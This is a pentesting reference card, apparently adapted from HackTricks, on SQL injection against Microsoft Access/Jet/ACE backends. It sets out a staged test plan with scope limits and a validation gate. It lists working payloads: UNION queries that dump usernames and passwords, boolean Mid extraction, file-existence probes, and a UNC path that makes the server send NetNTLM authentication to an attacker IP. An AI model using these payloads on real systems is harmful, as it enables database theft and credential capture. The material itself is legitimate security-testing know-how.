# MS Access (Jet/ACE) SQL Injection

`pentesting-web/sql-injection/ms-access-sql-injection.md` · **vuln** · [raw HackTricks page](../../../knowledge/raw/pentesting-web/sql-injection/ms-access-sql-injection.md)

> SQLi against MS Access/Jet/ACE where no comments or stacked queries exist, FROM is mandatory in subqueries, and chaining-equals + Mid boolean exfiltration, MSysObjects enumeration, error-based filesystem disclosure, and FROM...IN UNC paths enable data theft and NTLM-capture pivots.

## Fire when you see (fingerprints)
- ASP / classic .asp endpoints with numeric or string injection point
- Error messages mentioning Jet/ACE, 'database format is invalid', or Microsoft Access
- '--' does not comment; %00 (NUL) sometimes truncates statement
- Behavior indicating mandatory FROM in subqueries and no LIMIT/stacked-query support


## Test Plan
> Senior-tester execution order for this class. Each case — *trigger* (precondition/observable to confirm first) · *do* (exact action/payload) · *expect* (the signal that means susceptible) · *→* pass/fail routing · floor note where a rung is dangerous. This plan is the executable overlay; the Detection/Exploitation/Payloads sections below are its reference. The card feeds hypotheses — prove on-target and pass the 8-gate before it is a finding.

**P0 · Precondition & trigger-confirm**
- [P0.1] *do:* confirm Jet/ACE/Access — an ASP/`.asp`(`.asmx`) endpoint with an injection point AND an Access tell: error text naming Jet/ACE / "database format is invalid" / Microsoft Access, `--` does **not** comment, `%00` sometimes truncates, FROM mandatory in subqueries · *expect:* one Access-specific tell · *→* pass: P1 · fail: **class not present — target is PHP 8.5.7/nginx/Vue with zero Jet/ACE markers anywhere; stop.** Re-open only for a legacy `.asp`/Access-backed vhost discovered in the wildcard.
- [P0.2] owned-account context if the injectable endpoint is authed; proxy on; operator fires; baseline the injectable request. **Floor:** Mid/boolean extraction is inherently request-heavy — the program forbids automated abuse **and** exfiltration, so this plan proves the primitive on **one benign cell** and stops; never bulk-walk a table. (A staging host with `display_errors=On` may leak `/var/www/…` paths, but if it runs a separate DB a staging error-leak does not necessarily reach prod — confirm the DB is the production one before rating impact.)

**P1 · Surface mapping**
- [P1.1] Classify the injection point: numeric vs string; error-visible vs blind; UNION-capable (needs a valid table + `FROM`) vs boolean-only (chaining-equals).

**P2 · Detection probes**
- [P2.1] Concat fingerprint — *do:* `1' UNION SELECT 'web' %2b 'app' FROM <validtable>%00` and the `%26` variant (card Payloads) · *expect:* `webapp` rendered ⇒ Access concat + injection confirmed · *→* pass: P3 · fail: P2.2.
- [P2.2] Quote-balance (no comment) — *do:* since `--` is not a comment, balance with a trailing `WHERE ''='` or truncate with `%00` (card Bypasses) · *expect:* a stable valid-vs-broken page delta · *→* pass: P3 · fail: P2.3.
- [P2.3] Error-based path/file oracle — *do:* `1'+UNION+SELECT+1+FROM+FakeDB.FakeTable%00` (nonexistent DB) → web-root absolute path in the error; `1'+UNION+SELECT+name+FROM+msysobjects+IN+'\boot.ini'%00` → "database format is invalid" iff the file exists (card Payloads) · *expect:* path leak / file-existence oracle · *→* pass: P3 · fail: errors concealed or not Access.

**P3 · Confirmation**
- [P3.1] Deterministic boolean oracle on ONE benign/known value — chaining-equals Mid on the current row: `'=(Mid(username,1,1)='<correct>')='` (true) vs `'…='<wrong>')='` (false); *expect:* two stable, opposite responses to the single changed char. **Floor:** prove the oracle on a known/own value; do **not** walk a credential table.

**P4 · Exploitation ladder**
- [P4.1] Read-primitive proof — recover a **single** non-sensitive character via `Mid`+`TOP N … ORDER BY <unique key>` (card Payloads) · *expect:* one correct char ⇒ read primitive demonstrated. **Stop** — one cell proves it; a full dump = exfiltration + automated abuse (forbidden).
- [P4.2] UNC NetNTLM coercion (only if `FROM … IN` is permitted) — *do:* `' UNION SELECT 1 FROM SomeTable IN '\\<oob-host>\x\dummy.mdb' WHERE ''='` (card Payloads) · *expect:* inbound SMB auth at your listener carrying a NetNTLM challenge-response from the DB process identity ⇒ SQLi-to-UNC pivot. **Floor:** a DNS/connection hit alone is **not** proof of auth (card Notes) — capture the challenge as an existence proof **only**; no relay, no crack (lateral movement forbidden). `AllowQueryRemoteTables=0`/Azure may block it.

**P5 · Escalation & chaining**
- [P5.1] NetNTLM → places-to-steal-ntlm-creds (card *Related*): report the coercion as OOB/NTLM existence; relay/crack is out-of-floor. If the backend was misidentified, re-route via sql-injection/README.

**P6 · Validation (8-gate) & evidence**
- [P6.1] Capture: baseline req/resp, the injected req/resp, the single changed variable, the true-vs-false oracle pair, the one recovered benign cell, raw HTTP + screenshot (OOB listener capture for P4.2) + video PoC. Run the 8-gate (Reproducible · Deterministic · In-scope · Security-relevant · Evidenced · Non-speculative · Honestly-assessed). Severity = demonstrated ceiling (read primitive on one cell; NetNTLM-coercion existence) — not an imagined full dump. Confound check: a network timeout mistaken for a boolean oracle (card Notes).

**P7 · Write-back**
- Record confirmed / refuted / blocked-by-control + evidence path to this card's `## Live results` (+ `status`) and engagement memory. A P0.1 fail (no Access/Jet on this estate) is itself a first-class refutation — log it so the class is not re-fired at www.


## Validator

> Discovery ≠ validation (`methodology/VALIDATORS.md`). The finder proposes; a clean-context validator observes this oracle on a replay. The finder never sets `confirmed` or severity.

- **Oracle (signal = real):** a stable, repeated content delta between a TRUE and a FALSE chaining-equals predicate differing in exactly one changed char, evaluated on ONE benign/known cell (never the real credential table) — `'=(Mid(<col>,1,1)='<correct>')='` vs `'…='<wrong>')='` return opposite, byte-stable responses. Access has NO native `SLEEP`/`WAITFOR`, so a network-timeout delay is NOT a dependable oracle (reject it as noise). Error-based variant: a deterministic page/error delta from the file-existence / web-root oracle. The UNC pivot confirms separately via an inbound SMB/NetNTLM hit.
- **Success shapes:** boolean (no table name needed) — weird chained-equality syntax accepted + opposite TRUE/FALSE pages; concat fingerprint `1' UNION SELECT 'web' %2b 'app' FROM <validtable>%00` (and the `%26` variant) rendering `webapp`; numeric-point `IIf(...,0,'ko')` type-mismatch error/no-error delta (IIf evaluates BOTH branches — a remote/error expression in either branch fires regardless of the condition); error-based filesystem — a nonexistent-DB select leaks the web-root absolute path, `UNION SELECT name FROM msysobjects IN '\boot.ini'%00` → "database format is invalid" iff the file exists; UNC/NetNTLM OOB `' UNION SELECT 1 FROM SomeTable IN '\\<oob>\x\dummy.mdb' WHERE ''='` → inbound SMB auth carrying a NetNTLM challenge-response at your listener (a DNS/connect hit alone is reachability, NOT auth; may be blocked by `AllowQueryRemoteTables=0` / Azure). Reject a network timeout read as a boolean oracle.
- **Benign proof (floor):** prove the boolean oracle on ONE known/own cell (one correct char) then STOP — no credential-table walk, no bulk `Mid` extraction (exfiltration + automated abuse forbidden); the file oracle on a benign path (`boot.ini` existence), never secret files; NetNTLM = existence proof only, no relay, no crack.
- **Severity:** set by the oracle from demonstrated reach via `methodology/SEVERITY-RUBRIC.md` (precondition recorded separately from impact). Anchor: error/path-leak only = Low; boolean oracle confirmed with no reachable data path = Medium; one benign/own-cell read primitive demonstrated (proven data path) = High; NetNTLM-coercion existence = High (cred-leak); scored at the single cell proven, never an imagined full dump.
- **Fallback:** clean deterministic oracle (boolean content delta / error-based file-existence / OOB NetNTLM capture).

**Dedup:** per-input · key = {injectable param × route-template} — each injection point is its own finding (`methodology/FINDING-LIFECYCLE.md §4`)


## Detection
- Confirm string concat with & (%26) and + (%2b): 1' UNION SELECT 'web' %2b 'app' FROM table%00
- Comment via %00 or balance quote: 1' UNION SELECT 1,2 FROM table WHERE ''='
- Table existence/count: -1' AND (SELECT COUNT(*) FROM <table>)>=0%00 (succeeds even empty; error if visible for nonexistent)
- Web root full path: UNION SELECT from nonexistent DB -> error leaks path
- IIf type-mismatch oracle for numeric injection points when error/no-error distinguishable


## Exploitation
- UNION requires valid table name + FROM: -1' UNION SELECT username,password from users%00
- Chaining-equals + Mid boolean exfil without table name: '=(Mid(username,1,3)='adm')='
- TOP N + ORDER BY unique key for row selection: '=(Mid((SELECT TOP 1 username FROM usernames ORDER BY id),1,3)='Alf')='
- Brute table names: '=(select+top+1+'lala'+from+<table>)=' ; brute columns: '=column_name=' or -1' GROUP BY column_name%00
- Nth-row via nested TOP (ORDER BY ASC then DESC): SELECT TOP 1 username FROM (SELECT TOP 10 id,username FROM users ORDER BY id ASC) ORDER BY id DESC
- Enumerate tables from MSysObjects where type In (1,4,6) (often not readable)


## Escalation
- Boolean/Mid exfiltration -> dump credentials from current or named table
- Error-based filesystem disclosure: web root path, file existence (UNION SELECT name FROM msysobjects IN '\boot.ini'%00), .mdb filename guessing
- FROM <table> IN '\\attacker\share\probe.mdb' -> server contacts attacker SMB -> NetNTLM challenge-response capture (SQLi-to-UNC pivot)
- Crack recovered .mdb password with Access PassView


## Bypasses
- No comment delimiter -> balance quote with WHERE ''=' instead of --/%00
- No table name needed -> chaining-equals Mid boolean extraction of current row
- No native SLEEP/WAITFOR -> timing via slow/non-answering UNC (unreliable oracle)


## Payloads
```
-1' UNION SELECT username,password from users%00
'=(Mid(username,1,3)='adm')='
IIf(Mid((SELECT TOP 1 username FROM (SELECT TOP 10 id,username FROM users ORDER BY id ASC) ORDER BY id DESC),1,1)='a',0,'ko')
' UNION SELECT 1 FROM SomeTable IN '\\10.10.14.3\doesnotexist\dummy.mdb' WHERE ''='
1'+UNION+SELECT+name+FROM+msysobjects+IN+'\boot.ini'%00
```


## Tools
- sqlmap (common-tables.txt)
- nibblesec MSAccessSQLi list
- Access PassView (.mdb password recovery)


## Notes
- IIf evaluates BOTH branches — do not assume error/remote expression runs only in the selected branch
- Last(field) is an aggregate not a LAST row limiter; TOP without ORDER BY returns arbitrary rows (order by unique key)
- Jet/ACE remote-table IN path can be disabled via AllowQueryRemoteTables=0 (KB5002984; registry path differs x86/x64 Jet vs ACE)
- 2023 Check Point linked-table NTLM research targets the Access desktop client, NOT proof server-side IN clause reaches arbitrary ports
- Network timeout alone is not a dependable boolean oracle; DNS/connection hit does not prove SMB authentication


## Related
- sql-injection/README.md
- windows-hardening/ntlm/places-to-steal-ntlm-creds.md
